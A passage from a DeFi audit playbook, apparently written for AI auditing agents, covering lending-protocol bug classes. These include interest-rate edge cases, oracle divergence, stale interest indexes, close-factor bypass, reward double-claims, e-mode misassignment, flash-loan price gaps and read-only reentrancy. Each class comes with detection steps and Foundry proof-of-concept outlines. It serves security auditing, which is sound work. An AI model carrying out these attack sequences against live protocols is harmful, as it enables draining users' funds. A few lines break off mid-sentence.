  3. Is the denominator ever `totalSupply` (shares outstanding) rather than `totalCash + totalBorrows`? If `totalSupply` can be zero (all shares redeemed), division by zero is possible.
  4. Does the protocol protect against `totalLiquidity = 0`? Is there a `if (totalLiquidity == 0) return 0` guard?
  5. Can an attacker flash-drain cash from the market in one block, call `accrueInterest()` (which computes the IR in the zero-cash state), and have the resulting interest rate be MAX or revert?
  6. If it reverts: the market is bricked until someone deposits. For any protocol with a dependency on `accrueInterest()` succeeding (e.g., `mint()` calls `accrueInterest()` first), the entire market is frozen.
- **RUN-IT (PoC):** Foundry fork. Flash drain all cash from a market (send underlying tokens to attacker via reentrancy or direct test manipulation). Call `accrueInterest()`. Assert: tx REVERTS with "division by zero" OR returns an IR value > 1e36 (absurdly high). If reverts: call `mint(1)` and assert it also REVERTS (market bricked). The PoC shows the flash-drain vector can brick the market for ordinary users.

---

### E8.7 — Capital-Constraint Reality Gate (Flash Loan Assumption Fails on Chain X)

- **Finds:** A protocol's threat model assumes "flash loans are always available, so users can instantly access any liquidity for attacks." On chains without Aave/Balancer/Uniswap flash loan infrastructure (Stacks/Clarity, Soroban, Cosmos chains, early L2s), this assumption is WRONG. An attack that requires flash loan capital is NOT executable — meaning the exploit's entry point is the attacker's OWN capital requirement, dramatically changing the attack economics and the severity rating.
- **Where / trigger:** Any vulnerability marked "exploitable via flash loan" on a non-EVM chain; Clarity (Stacks sBTC lending markets, ALEX), Soroban (Blend protocol), CosmWasm (Mars Protocol), Move (Aptos/Sui). Also: EVM chains but very early after deployment (no liquidity pools yet = no flash loan source).
- **Edge angle:** This is a REALITY GATE, not a vulnerability itself — it modifies severity of other findings. Most bounty submissions assume flash loans without checking availability. If flash loans ARE available, the attack is costless. If NOT, the attack requires N×USD of capital and the expected value drops dramatically. Getting this right prevents both over-reporting (claiming Critical for a no-flash-loan chain) and under-reporting (missing High-Capital attacks that are still profitable at large scale).
- **Detection steps:**
  1. Identify the chain: EVM mainnet/major L2 → flash loans available (Aave, Balancer, Uniswap V3 provide them permissionlessly).
  2. Non-EVM chains: Stacks → NO native flash loans in Clarity (as of 2026-06-29; sBTC bridge lacks flash loan primitives); Soroban → Blend protocol supports flash loans within protocol, but no permissionless Aave-equivalent; Cosmos → most chains lack native flash loan infrastructure unless the protocol builds its own.
  3. For any finding that requires flash loan capital: go to the chain's main lending protocol DEX. Check: does it expose a `flashLoan()` or `flashSwap()` function? If not, recalculate attack economics with attacker using own capital.
  4. Recalculate: if attacking a $10M pool requires $5M of own capital and earns $50k profit, the attack is economically viable only for well-capitalized actors. That changes severity from Critical to High or even Medium depending on the program.
  5. For Stacks Clarity: check if atomicity guarantees hold (Stacks post-conditions, `.check`). Some flash-loan-style attacks (take-and-repay-in-same-tx) may still be possible via `contract-call?` chaining within one transaction if the protocol allows it.
- **RUN-IT (PoC):** Foundry fork (for EVM): verify that a flashloan from Aave V3 is available for the target asset. On non-EVM: write a Clarinet `simnet` test that attempts the same attack WITHOUT flash loan capital. Assert the required capital as a Foundry `deal()` prerequisite, and document the ROI: `(profit - capital_cost) / capital_cost`. If ROI < 10%, note as Low-Capital-Barrier instead of Critical.

---

### E8.8 — Seize-Amount Rounding via Dual-Oracle Price Path (Discrepancy Extraction)

- **Finds:** A liquidation protocol uses oracle A to value collateral and oracle B to value debt (or uses different staleness thresholds for each). A stale or manipulated delta between the two oracles creates a seize-amount calculation that gives the liquidator more collateral than the economic equivalent of debt repaid — i.e., the liquidation incentive is exceeded silently.
- **Where / trigger:** Protocols that source collateral price from one oracle (e.g., Chainlink ETH/USD) and debt price from another (e.g., a TWAP-based price from an AMM); protocols with per-asset oracle configuration where different markets have different oracle freshness windows. AAVE V3's `seizeCollateral = debtValue * liquidationBonus / collateralPrice` — if `collateralPrice` is stale-low and `debtValue` is fresh-high, the liquidator receives more collateral than warranted.
- **Edge angle:** Requires two oracles diverging simultaneously, which only happens at specific moments (oracle update lag, chainlink heartbeat boundary, Sequencer downtime on L2). Auditors check each oracle individually. The cross-oracle interaction is only exploitable at the exact moment of divergence. MEV bots that monitor oracle divergence can time this precisely.
- **Detection steps:**
  1. Find the liquidation seize calculation. How many oracle reads does it use? Is collateral valued by a different oracle than debt?
  2. Check each oracle's update frequency / heartbeat. If collateral oracle updates every 24h and debt oracle updates every 1h, there is a 1h window per day where they may diverge.
  3. Compute worst-case divergence: if collateral oracle is 1% stale (understates price), the liquidator receives ~1% extra collateral above the incentive. On $1M positions: $10k per liquidation event.
  4. Check L2 sequencer uptime oracle (AAVE V3 uses this). During sequencer downtime: prices go stale. When sequencer resumes, the first liquidation block has maximally stale prices. Oracle manipulation may not be needed — natural divergence is enough.
  5. Fork-simulate: `vm.mockCall(oracle_A_address, ...)` to return a 5% stale price for collateral. Check seize amount vs fair value.
- **RUN-IT (PoC):** Foundry fork. `vm.mockCall(collateralOracle, abi.encodeWithSelector(latestRoundData.selector), abi.encode(0, price * 95/100, block.timestamp - 2 days, ...))` (stale collateral price). Create undercollateralized position (at the stale price). Call `liquidate`. Assert `seize_amount / repay_value > 1 + liquidation_bonus`. The difference is the extracted value.

---

### E8.9 — Missing accrueInterest() Before State Read (Stale-Index Borrow / Liquidate)

- **Finds:** A function reads `borrowIndex` (or any time-dependent state like `exchangeRate`, `totalBorrows`) WITHOUT calling `accrueInterest()` first, operating on a stale index. The result: a borrow balance that is lower than the true current balance (interest from the last accrual block to now is not included), meaning the user can borrow more than their collateral allows, or a liquidation can be blocked (position looks healthy on the stale index but is actually undercollateralized). This is the canonical Compound-fork gap: `accrueInterest()` must be called at the top of EVERY function that reads interest-bearing state.
- **Where / trigger:** Any Compound V2 fork; grep for functions that read `borrowIndex`, `exchangeRate`, `totalBorrows`, `totalReserves` WITHOUT preceding them with `accrueInterest()`. Key functions to check: `borrowBalanceCurrent()`, `liquidateBorrow()`, `getAccountLiquidity()`, `seizeInternal()`, any view function that is also used in a downstream computation. Note: `borrowBalanceStored()` (stale, by design) vs `borrowBalanceCurrent()` (must accrue) — ensure callers use the correct variant.
- **Edge angle:** The bug is architectural: it requires knowing WHICH functions are supposed to accrue and WHICH are "snapshot" views. In forks, functions are added without uniformly applying the `accrueInterest()` prerequisite. Reviewers checking individual functions in isolation often miss that the caller is using a stale-by-design view in a context that requires freshness. E8.2 is about *pause* stopping accrual; E8.9 is about a function that *never* accrues — a subtle but distinct class.
- **Detection steps:**
  1. Build a list of all functions that read `borrowIndex`, `exchangeRate`, `totalBorrows`. For each: does it call `accrueInterest()` (or an equivalent `_accrueInterest()` modifier) before reading?
  2. Identify "hot paths": borrow entry, liquidation entry, health-factor computation, collateral seize. Each MUST accrue before reading.
  3. Check view functions used in non-view paths: if `getHealthFactor()` is a view (cannot call `accrueInterest()` which writes state) but is used by `liquidate()` to gate entry — then `liquidate()` must call `accrueInterest()` BEFORE calling `getHealthFactor()`.
  4. Test: open a borrow position. Advance time by 1 year WITHOUT calling `accrueInterest()`. Call `liquidate()`. Does it use the stale `borrowIndex` (year-old debt balance) to decide if liquidation is valid? If yes: the position's true current debt is higher (interest accrued) but the liquidation check uses the stale lower value — borrower avoids liquidation they should have triggered.
  5. Check adapter/wrapper contracts: protocols that wrap Compound markets and add extra logic often forget to propagate the `accrueInterest()` call through the wrapper before reading state.
- **RUN-IT (PoC):** Foundry fork. Open a borrow at 98% LTV. `vm.warp(block.timestamp + 365 days)` (do NOT call `accrueInterest()`). Call `getAccountLiquidity(borrower)`. Assert it returns "healthy" (using stale `borrowIndex` from 1 year ago). Now call `accrueInterest()` manually. Call `getAccountLiquidity(borrower)` again. Assert it returns "undercollateralized." The delta between the two calls = the stale-read window. Then call `liquidate()` WITHOUT first calling `accrueInterest()`. Assert: tx reverts with "not liquidatable" even though the true debt makes the position insolvent — demonstrating a liquidation block.

---

### E8.10 — Close-Factor / Max-Liquidation Bypass (Liquidate >50% in One Block)

- **Finds:** A Compound-style protocol sets a `closeFactor` (e.g., 50%) to limit how much of a borrower's debt can be liquidated in a single call, preventing "liquidation cliff" scenarios where borrowers lose all collateral at once. A bypass exists when: (a) a liquidator calls `liquidateBorrow()` multiple times in the same block against the same borrower (same-block multi-call), (b) the close-factor check uses the STALE debt balance (before accrual) so the cap is computed on an outdated amount, (c) the close-factor is applied per-call but not per-block, or (d) an attacker uses two wallets and coordinates calls to exceed the cap.
- **Where / trigger:** Compound V2 `liquidateBorrow()` with `closeFactor` check: `require(repayAmount <= borrowBalance * closeFactor / 1e18)`; any Compound fork with a `_setCloseFactor()` function; AAVE V3 uses a liquidation threshold but no explicit close-factor per-call — check per-call repayment caps. Also: protocols where `closeFactor` is set per-market and can differ (attacker picks the market with the highest closeFactor).
- **Edge angle:** Same-block multi-call bypass is the most common variant — the close-factor caps one call, not the total. If the first `liquidateBorrow()` succeeds and reduces debt by 50%, a second call can then liquidate 50% of the remaining 50% = 75% total in one block, far exceeding a 50% intended cap. Protocols that intend the cap to be "per borrower per block" but implement it as "per call" have this gap.
- **Detection steps:**
  1. Find `closeFactor` enforcement. Is it `repayAmount <= maxRepay` where `maxRepay = borrowBalance * closeFactor`? Or is it per-call only?
  2. Simulate two consecutive `liquidateBorrow()` calls in the same block against the same borrower:
     - Call 1: repay `closeFactor * initialDebt` → liquidated 50%.
     - Call 2: repay `closeFactor * (initialDebt * 0.5)` → liquidated 25% more = 75% total.
     - Does the second call succeed? If yes: close-factor bypass.
  3. Check: is there a `require(msg.sender not already liquidated this borrower this block)` guard? Almost never present.
  4. Check the health-factor path post-first-liquidation: does the borrower's position become over-collateralized after Call 1 (making Call 2 impossible by the HF gate)? If yes: the bypass is mitigated naturally. If the position stays undercollateralized after 50% liquidation, Call 2 can proceed.
  5. Worst case: protocol has `closeFactor = 100%` for "high-risk" markets. Any overcollateralized position in that market can be fully liquidated in one call — design choice or bug?
- **RUN-IT (PoC):** Foundry fork. Open borrow at 105% LTV (mildly undercollateralized). Loop: call `liquidateBorrow(borrower, repayAmount=closeFactor*debtBalance, cToken)` twice in the same block (same Foundry test, no block advance). Assert `totalSeized / initialCollateral > closeFactor` (more than the cap was taken). If the second call reverts with "borrow too much" (HF gate): record that the bypass is naturally mitigated and close the finding.

---

### E8.11 — Dust / Min-Debt Unprofitable-to-Liquidate → Permanent Bad Debt

- **Finds:** Two related but distinct sub-bugs: (a) **dust positions** — borrow positions below a minimum size where the gas cost of liquidation exceeds the liquidation incentive, so no liquidator will call `liquidate()`, leaving the bad debt permanently on the protocol; (b) **seize-exceeds-collateral revert** — the liquidation computation requests `seizeTokens > available collateral`, causing `liquidateBorrow()` to revert, leaving an insolvent position permanently unliquidatable.
- **Where / trigger:** (a) Protocols without a minimum borrow size (`minBorrowAmount`); any market where assets have high gas overhead and low value (low-TVL isolated pools). (b) Compound V2 `seizeInternal()`: `require(seizeTokens <= collateralBalance)` — if `seizeTokens` computed from the formula exceeds the collateral balance (because collateral was partially seized in an earlier liquidation), the call reverts. Functions: `liquidateBorrow()`, `seizeInternal()`, `getAccountLiquidity()`.
- **Edge angle:** (a) Dust positions are a systemic risk, not a single-tx attack. Auditors check liquidation math but rarely ask "what is the minimum profitable liquidation size?" and verify the protocol enforces it. (b) The seize-exceeds-collateral revert is created by the protocol's OWN liquidation calls: each partial liquidation seizes some collateral; if the borrower's collateral falls below the `seizeTokens` required to make the liquidator whole at the incentive rate, all subsequent liquidations revert. The position is now permanently zombie bad debt.
- **Detection steps:**
  1. (Dust) Compute minimum profitable liquidation: `minProfitable = gasCost / (liquidationIncentive / collateralPrice)`. For ETH at $2000, gas = 200k gwei = 0.2 ETH = $400: minimum position value for profitable liquidation ≈ `$400 / 0.05 = $8000`. Does the protocol allow borrows < $8000? If yes: dust positions are economically unliquidatable.
  2. (Seize revert) Trace the seize formula: `seizeTokens = repayAmount * liquidationIncentive * priceBorrowed / (priceCollateral * exchangeRate)`. Under what conditions does `seizeTokens > collateralBalance`? Occurs when: collateral price crashes severely AND partial liquidations already reduced collateral. Test: create a position, crash collateral price 90%, call `liquidateBorrow()` with `repayAmount = closeFactor * debt` — assert `seizeTokens` in the calculation, verify it is <= collateral.
  3. Check: does the protocol have a "bad debt write-down" mechanism that triggers when `seizeTokens > collateralBalance`? (Morpho Blue has this; Compound V2 does not.)
  4. Simulate: open 10 positions of size `$100`. Crash collateral price 80% (still overcollateral-marginally). Do ANY of the positions become dust (below profitable liquidation threshold)? Check on-chain liquidation bot activity for the protocol — any positions >30 days unliquidated are candidates.
  5. Cross with E8.3: if positions go dust (unliquidatable), bad debt may be socialized lazily, enabling the E8.3 race.
- **RUN-IT (PoC):** Foundry fork. (a) Dust: `borrow(1e6)` (1 USDC). Crash oracle 80%. Call `liquidateBorrow()`. Assert: tx succeeds but `profit_to_liquidator < gas_cost` (compute with `vm.snapshotGasLastCall()`). Document: "No rational liquidator will close this position. Dust bad debt accumulates permanently." (b) Seize revert: open position, call `liquidateBorrow()` twice (each seizes 50% of collateral). Third call: assert `liquidateBorrow()` REVERTS with a seize-exceeds-collateral error, while `getAccountLiquidity()` still returns the position as undercollateralized — proving it is permanently unliquidatable.

---

### E8.12 — Reward (COMP-Style) Double-Claim / Accrual Drift

- **Finds:** In protocols with COMP-style reward distribution (`compAccrued[user]` updated via `distributeSupplierComp` / `distributeBorrowerComp`), a user can claim rewards double or more by: (a) transferring cTokens between addresses before the claim triggers reward accrual for the new holder, (b) claiming on both the supplied AND borrowed balance when the protocol double-counts the user's activity, (c) accrual skipping — if `accrueInterest()` is not called before reward distribution, the reward calculation uses a stale index, causing permanent drift between total emitted rewards and total claimable rewards.
- **Where / trigger:** Compound V2's `claimComp()` → `distributeSupplierComp()` / `distributeBorrowerComp()`; any protocol with `rewardIndex[market][user]` tracking and `transfer()` hooks that update reward accrual. Functions: `claimComp(address holder)`, `transfer(to, amount)`, `transferFrom()`. State: `compSupplyIndex[market]`, `compBorrowIndex[market]`, `compSupplierIndex[market][supplier]`, `compAccrued[user]`.
- **Edge angle:** The transfer-before-claim variant exploits the fact that `transfer()` calls `distributeSupplierComp(src)` and `distributeSupplierComp(dst)` — but if the destination address has never interacted with the market, its `compSupplierIndex` is unset (zero), and the accrual formula `(supplyIndex - supplierIndex) * balance` overestimates accrued rewards for the destination. Auditors check `claimComp()` in isolation but rarely trace through `transfer()` → `distributeSupplierComp()` → `compAccrued` → `claimComp()`.
- **Detection steps:**
  1. Find `distributeSupplierComp()` and `distributeBorrowerComp()`. When are they called? Only on `transfer`? Only on `claimComp`? Or both?
  2. Check: what is the initial value of `compSupplierIndex[market][newHolder]` for an address that has never interacted? Zero? Or set to `compSupplyIndex[market]` (current index, meaning "start accruing from now")? If zero: new holders accrue from genesis, allowing a large retroactive claim.
  3. Trace the transfer attack: Alice holds 1M cUSDC for 100 days (accruing rewards). Alice transfers to Bob (new address, `compSupplierIndex=0`). Bob calls `claimComp()`. Does Bob receive rewards accrued since genesis (all of protocol history × his current balance) rather than since the transfer?
  4. Double-count: does the protocol accrue rewards on both the supply position AND the borrow position for the same underlying? Can a user supply X and borrow X from the same market, receiving reward on both sides simultaneously, effectively earning twice the rate?
  5. Accrual drift: if `accrueInterest()` is not called before `distributeSupplierComp()`, the `supplyIndex` used for reward computation may lag. Over many blocks: `totalCompAccrued > totalCompEmitted` (drift). Can a user exploit this to claim more than their share before the index corrects?
- **RUN-IT (PoC):** Foundry fork. (a) Transfer-exploit: Alice supplies, holds 30 days (rewards accrue to Alice's index). Transfer to Bob (fresh address). Bob calls `claimComp()`. Assert `Bob.compAccrued > reward_for_30_days` (Bob claimed from genesis, not from transfer). Compare to what Alice would have claimed had she not transferred. (b) Double-count: supply and borrow equal amounts in the same market. Call `claimComp([market, market], [market, market], true, true)` (supply=true, borrow=true). Assert total claimed > single-sided expected. (c) Drift: advance 1000 blocks without calling `accrueInterest()`. Call `claimComp()`. Assert `claimed > emitted_by_index_calculation`.

---

### E8.13 — E-Mode Category Assignment via Permissionless Listing Path / Isolation-Mode Cap (AAVE V3 Fork)

- **Finds:** **Primary (code-level, externally payable):** In AAVE V3 forks that implement a permissionless or governance-minimal asset listing path (e.g., factory-pattern pool deployment, open `initReserve()` calls, or a `PoolConfigurator` that assigns e-mode category ID from caller-supplied calldata without on-chain correlation validation), a new asset can be added to an existing high-LTV e-mode category at the code level — no privileged misconfig required. A user supplies the newly-listed low-cap or volatile asset, activates e-mode for the ETH-correlated category the asset was programmatically assigned to, and borrows at 97% LTV instead of the correct 80%, creating systematic undercollateralization when the assets decorrelate. **Secondary (misconfig-conditional — PROGRAM-CONDITIONAL):** In forks where ALL e-mode assignments require offline governance keys not in the bounty's trusted-actor scope, this finding depends on a privileged misconfiguration precondition and is OOS per §2 victim-gate. Tag as
- **Where / trigger:** AAVE V3 `PoolConfigurator` functions: `setAssetEModeCategory()`, `setEModeCategory()`, `initReserve()`, `configureReserveAsCollateral()`; any factory or registry that maps a new asset to a category ID in code without a correlation whitelist or on-chain validation gate; protocol storage `_reserves[asset].id` and `EModeCategory` structs; open listing contracts on AAVE V3 forks deployed on emerging chains. On-chain config: query `pool.getEModeCategoryData(categoryId)` and `pool.getReserveData(asset).eModeCategoryId`. Isolation mode: `setDebtCeiling()` — a ceiling above the collateral asset's market cap is effectively non-binding.
- **Edge angle:** The code-level trigger is not a read of a wrong governance parameter — it is a missing validation in the listing or category-assignment code path itself. The key distinction is reachability without a privileged key: an agent must verify this BEFORE characterizing the severity. Reviewers who audit only steady-state configuration (and not the asset listing flow) miss the permissionless path. The secondary misconfig scenario looks HIGH but collapses to OOS under §2; conflating the two is the canonical false-positive trap on AAVE V3 forks.
- **Detection steps:**
  0. **GATE (run before all other steps):** Read `PoolConfigurator.setAssetEModeCategory()` (or the fork's equivalent). Can any caller supply a `categoryId` for a newly listed asset, or is the function restricted to a timelock/admin? If exclusively privileged: **tag PROGRAM-CONDITIONAL, note as
  1. If the assignment path is reachable without a privileged key: query all e-mode categories — for each `categoryId`, read `EModeCategory.ltv`, `EModeCategory.liquidationThreshold`, `EModeCategory.liquidationBonus`, and the assets assigned.
  2. For each newly listable asset slot: does the listing function validate that the new asset's volatility profile is consistent with the category's LTV? Is there an on-chain correlation oracle or a static whitelist enforcing it? If neither: any new asset can be assigned any category by the listing caller.
  3. Test: supply the newly-assigned volatile asset in category X (LTV 97%). Activate e-mode category X for a user. Borrow the correlated asset at 97% LTV. Assert the tx succeeds. Then `vm.mockCall` the oracle to crash the volatile asset 16%. Assert `pool.getUserAccountData(user).healthFactor < 1e18` — position underwater, demonstrating the elevated LTV created systematic insolvency risk.
  4. Isolation mode: query `debtCeiling[asset]` for each high-risk collateral. Is the ceiling set proportionally to the asset's on-chain liquidity and market cap? A ceiling of $100M against a $50M market-cap token is effectively absent. Document without filing if this is the only issue and the assignment path is privileged.
  5. Compute TVL at risk: `sum(supplyBalance[user] for user in e-mode categoryId == X)`. Scale the finding's dollar impact by TVL.
- **RUN-IT (PoC):** Foundry fork. Step 1 — confirm code-path reachability: call `poolConfigurator.setAssetEModeCategory(newAsset, categoryId)` as a non-admin address; if it REVERTS, tag PROGRAM-CONDITIONAL and halt. Step 2 (if accessible): `assertEq(pool.getReserveData(newAsset).eModeCategoryId, categoryId)`. `vm.prank(user); pool.setUserEMode(categoryId)`. `pool.supply(newAsset, 1e18)`. `pool.borrow(correlatedAsset, 0.97e18)`. Assert tx SUCCEEDS (97% LTV borrow against volatile asset). Step 3: `vm.mockCall(oracle, abi.encodeWithSelector(latestRoundData.selector), abi.encode(0, newAssetPrice * 84/100, block.timestamp, block.timestamp, 0))`. Assert `pool.getUserAccountData(user).healthFactor < 1e18` — position undercollateralized due to elevated LTV. Document the dollar loss at TVL scale.

---

### E8.14 — Utilization-Spike IR Griefing (Borrow-to-Spike / Donate-to-Crush)

- **Finds:** An attacker can manipulate the utilization rate of a lending market — either upward (by borrowing a large amount) or downward (by donating assets directly to the cash pool) — to move the interest rate to a griefing point. Upward spike: sends borrowers' APY from 5% to 1000%+, forcing them to quickly repay or face punishing rates. Downward crush: reduces lenders' APY to ~0, making the market unattractive. Neither is a *division by zero* (E8.6's domain); this is economically-rational-but-adversarial manipulation of the IR curve.
- **Where / trigger:** Any protocol with a kinked interest rate model (jump rate model) where the kink is at e.g. 80% utilization — above the kink, rates are 10–100×. A flash-loan-funded borrow to push utilization from 79% to 95% triggers the jump. Functions: `borrow()` (spike up), direct token `transfer()` to the market (crush down, increasing `totalCash` without minting shares). Protocols with very steep jump multipliers (>100× at max utilization) are highest-risk.
- **Edge angle:** This is distinct from E8.6 (which requires division by zero / market-freeze). The market functions correctly; it is the IR *curve* itself that is weaponized. Auditors rarely model adversarial utilization manipulation because the market "works as designed" — the attacker is simply using the protocol's own IR mechanics against other users. The griefing is economically rational if the attacker has a short position on the borrowed asset or a competing lending protocol.
- **Detection steps:**
  1. Read the IR model. Identify the kink point and the jump multiplier: e.g., `baseRate=0, multiplier=0.05, jumpMultiplier=3, kink=0.8`. Above kink: `APR = baseRate + kink*multiplier + (util-kink)*jumpMultiplier`.
  2. Compute the APR at 100% utilization: `APR_max = baseRate + kink*multiplier + (1-kink)*jumpMultiplier`. If `APR_max > 1000%`, a 1-block spike to 100% utilization punishes borrowers with enormous interest for that block.
  3. Flash-loan economics: can an attacker borrow enough to push utilization from current to 100% using a flash loan? What is the cost (flash loan fee + 1-block interest on the flash loan itself)? If cost < griefing benefit (short position PnL or competing protocol incentive): economically viable.
  4. Donate-to-crush: can a direct `transfer()` of the underlying token to the market contract increase `totalCash` (the denominator of utilization) without a corresponding increase in supply shares? If yes: sending a large donation crushes utilization → rate → lenders' yield drops to near zero. The attacker gets nothing directly but destroys the market's attractiveness.
  5. Check: does the protocol have any `maxUtilization` guard or flash-loan-resistant utilization calculation (e.g., uses utilization at block start, not block end)?
- **RUN-IT (PoC):** Foundry fork. (a) Spike: current utilization = 75%. Flash-borrow enough to push it to 95%. Call `accrueInterest()`. Assert `borrowRate() > 5 * initial_borrowRate`. Repay flash loan. Show that borrowers who had open positions paid the spike-rate interest for one block. Compute dollar cost to existing borrowers at TVL. (b) Crush: compute `requiredDonation = totalBorrows * (1/targetUtilization - 1) - currentCash`. Transfer `requiredDonation` of the underlying directly to the market. Call `accrueInterest()`. Assert `supplyRate() < 0.001 * initial_supplyRate` (near-zero lender yield). Document: "An attacker with $X can push lender yield to near-zero, destroying the market's attractiveness to lenders."

---

## Cross-Cutting Notes

**E7 × E8 overlap:** E7.6 (rounding in debt vs collateral accounting) feeds directly into E8.4 (self-liquidation seize rounding) — the same finding may have a two-step attack chain: first the rounding makes HF look better than reality (E7.6), then self-liquidation extracts the seize premium (E8.4). Check both together.

**E7 × E4 overlap (Accounting Conservation):** E7.2 (asymmetric rounding) naturally pairs with E4 (accounting conservation drift). If rounding systematically favors users, the conservation invariant `sum(balances) == totalAssets` will fail. Cross-file with the E4 agent.

**E8 × E7 overlap:** E8.9 (stale index) often compounds with E7.6 (debt/collateral rounding) — a stale borrow index underestimates debt, AND the rounding further skews health factor; the combined effect is worse than either alone.

**E8.11 × E8.9 chain:** A dust position that becomes unprofitable to liquidate (E8.11) can persist for months with no `accrueInterest()` call (because no liquidator touches it), causing its `borrowIndex` to drift further stale (E8.9). Eventually the position's true debt exceeds its collateral by a large margin, but the stale index makes it appear marginally undercollateralized — requiring a large up-front `accrueInterest()` call (expensive tx) before liquidation, making it even less profitable.

**Cross-chain applicability:**
- E7.1 (wrong guard constant): Move/Sui first (Cetus was Move); also applies to Solidity pre-0.8 unchecked blocks.
- E7.3 (impossible-value params): universal — EVM, Clarity, Move, CosmWasm all have this.
- E7.5 (precision scale mismatch): Clarity uses u128 with fixed 6-decimal convention; any protocol mixing u128 and STX micro-stacks (1e6) is vulnerable.
- E7.9 (div-before-mul): universal — integer truncation is consistent across EVM Solidity, CosmWasm Rust, Move; all truncate intermediate results.
- E7.10 (signed-rounding): EVM-specific in its exact semantics (truncate toward zero); Rust truncates toward zero too; Move uses u-only in most contexts.
- E7.12 (reward-accrual rounding): universal — staking reward patterns appear in EVM, CosmWasm, Clarity yield farms.
- E8.1 (empty-market attack): Any Compound fork on any EVM chain; check new Morpho markets with < 1000 USD TVL.
- E8.7 (capital-constraint reality gate): Stacks/Clarity, Soroban, CosmWasm — explicitly apply this gate to EVERY exploit that references flash loans.
- E8.9 (missing accrueInterest): EVM Compound forks only (Solidity); not applicable to non-Compound architectures.
- E8.13 (e-mode misassignment): AAVE V3 forks only; check which chains have AAVE V3 deployed and whether the e-mode categories are per-chain configured.

**Missing surface note (forward to other agents):** E8 does not currently cover liquidation auction MEV on Dutch-auction style protocols (Maker, Liquity). That variant belongs in E5 (oracle nuance) + E10 (cross-contract seams). Flag for those agents.

---

# W2-A8 — E10 + E11 + E15
# E10 — Cross-contract composition & seams

> **⚠ FLOOR, not ceiling.** GENERATOR (run first, for THIS target): list EVERY external contract the in-scope code calls AND every contract that can call it; at each boundary apply Pashov's three lenses — **flow-gap** (a callback fires mid-execution while the caller still trusts stale state), **numerical-gap** (rounding/units/decimals differ across the boundary), **trust-gap** (the two sides assume different prices/owners/invariants). The children below are exemplar seams proven on real exploits — never the full set. Every new dependency, callback, or trait-arg is a new seam to model adversarially.

> Core thesis: the contract under audit is never the whole system. The bug lives at the boundary — where execution hands off to a counterpart, where two price sources diverge, or where a hostile caller can inject flash-loan capital to expose a constraint that doesn't hold under adversarial liquidity. Pashov's three gap types (flow-gap, numerical-gap, trust-gap) provide the taxonomy.

---

### E10.1 — Flash-loan capital removal of economic constraints (single-block TWAP / spot-price mismatch)

- **Finds:** Protocols that price deposits on spot but withdrawals on TWAP (or vice versa) allow a one-block sandwich where flash-borrowed capital moves spot sharply, executes the favorable action, and repays — draining real reserves.
- **Where / trigger:** Any vault or lending market that reads `Uniswap V3 pool.slot0()` (spot), `reserves[0]/reserves[1]` from a V2 pool, or `balanceOf(pool)` to compute a share price or collateral value, WHILE a TWAP or external oracle is used in a different function. Pattern: `deposit()` priced by TWAP, `borrow()` or `withdraw()` priced by spot; or reversed. Also: ERC-4626 vaults used as collateral in a lending market where the lending market uses a TWAP of the vault token price — attacker inflates vault `totalAssets()` via donation, waits TWAP window, borrows against inflated rate, donates inverse.
- **Edge angle:** Auditors check TWAP vs spot *within* the vault. They miss the cross-protocol gap where **deposit logic lives in one contract and pricing logic lives in the counterpart lending market**. The temporal mismatch (TWAP averaging window) is invisible to a per-contract review. Cites: Harvest Finance 2020 (spot-price oracle via live Curve reserves); Mountain Protocol / wUSDM 2024 ($200K loss: ERC-4626 donation → Venus borrow, ~$716K bad debt absorbed by protocol per OZ report). Bunni September 2025 ($8.4M: Uniswap v4 hook LDF rounding + flash loan composed across Ethereum and Unichain).
- **Detection steps:**
  1. Map all price reads: grep for `slot0()`, `getReserves()`, `totalAssets()`, `balanceOf(pool)`, any function with "price" or "rate" in its name that reads on-chain state.
  2. For each, identify which *other contract* consumes this value (lending market, liquidation engine, reward emitter).
  3. Check if the producer uses spot and the consumer uses TWAP, or vice versa — specifically around `mint/deposit` vs `borrow/withdraw` pairs.
  4. Identify if flash loans can move the spot price enough to create a profitable gap before the TWAP reacts (TWAP catches up after ~30min window on Uniswap V3; attacker captures within single block).
  5. Check if the vault token (ERC-4626) is registered as collateral anywhere. If so, check whether the lending market prices it via `convertToAssets()` (manipulable) or an external feed.
- **RUN-IT (PoC):** Foundry fork on a pinned block where the target pool has low liquidity (easier to move). `forge test --fork-url <mainnet> --fork-block-number <N>`. Steps: (1) `deal(token, attacker, 0)` then `IFlashLoan(lender).flashLoan(bigAmount)`. In callback: (2) swap bigAmount into pool to move `slot0()` price 10-50%. (3) Call `deposit()` on vault at new (inflated/deflated) spot price. (4) Repay flash loan. (5) Call `borrow()` or `withdraw()` on counterpart contract that still reads old/stale price. Assert: `delta_profit > 0` i.e., extracted > deposited.

---

### E10.2 — Read-only reentrancy at seam with external pricing contract

- **Finds:** Protocol A calls Protocol B (e.g., Curve, Balancer) in a state where B's `get_virtual_price()` or `totalAssets()` is transiently inflated; A reads it for pricing via a `view` function mid-callback, bypassing the reentrancy guard on A.
- **Where / trigger:** Any protocol that uses Curve ETH pool's `get_virtual_price()`, Balancer's `getPoolTokens()`, or any external AMM's view function as a price oracle AND calls into the external pool (add/remove liquidity, swap) in the same path. Read-only reentrancy is not blocked by `nonReentrant` because it is a view call. Pattern code: `oracle.getPrice()` → calls `curve_pool.get_virtual_price()` → inside `removeLiquidity()` callback where curve's internal state is mid-transition.
- **Edge angle:** Tool detectors flag write reentrancy but not read-only variants. The Vyper `@nonreentrant` does NOT protect view functions. dForce (Feb 2023, $3.7M): attacker removed ETH from Curve pool in callback, mid-removal `get_virtual_price()` was elevated, dForce's lending market read it as collateral price → over-borrowed. Pattern documented by CertiK as "Curve Conundrum." Still appears in protocols that use Curve LP tokens as collateral without checking the Curve reentrancy lock (`locked` storage slot).
- **Detection steps:**
  1. Find all calls to external protocol view functions used for pricing (grep: `get_virtual_price`, `getSpotPrice`, `totalAssets`, `getAmountsOut`, `slot0`).
  2. Check if any codepath calls into the same external protocol before reading that view (i.e., the protocol both LPs into Curve AND reads `get_virtual_price`).
  3. Check if Curve's `reentrancy_lock` is checked before reading the price (many protocols skip this — the correct pattern is `IPool(pool).withdraw_admin_fees()` to test if reentrant).
  4. Look for protocols that accepted Curve LP tokens as collateral after 2022 — these are highest risk because the pattern was added to many lending forks ad hoc.
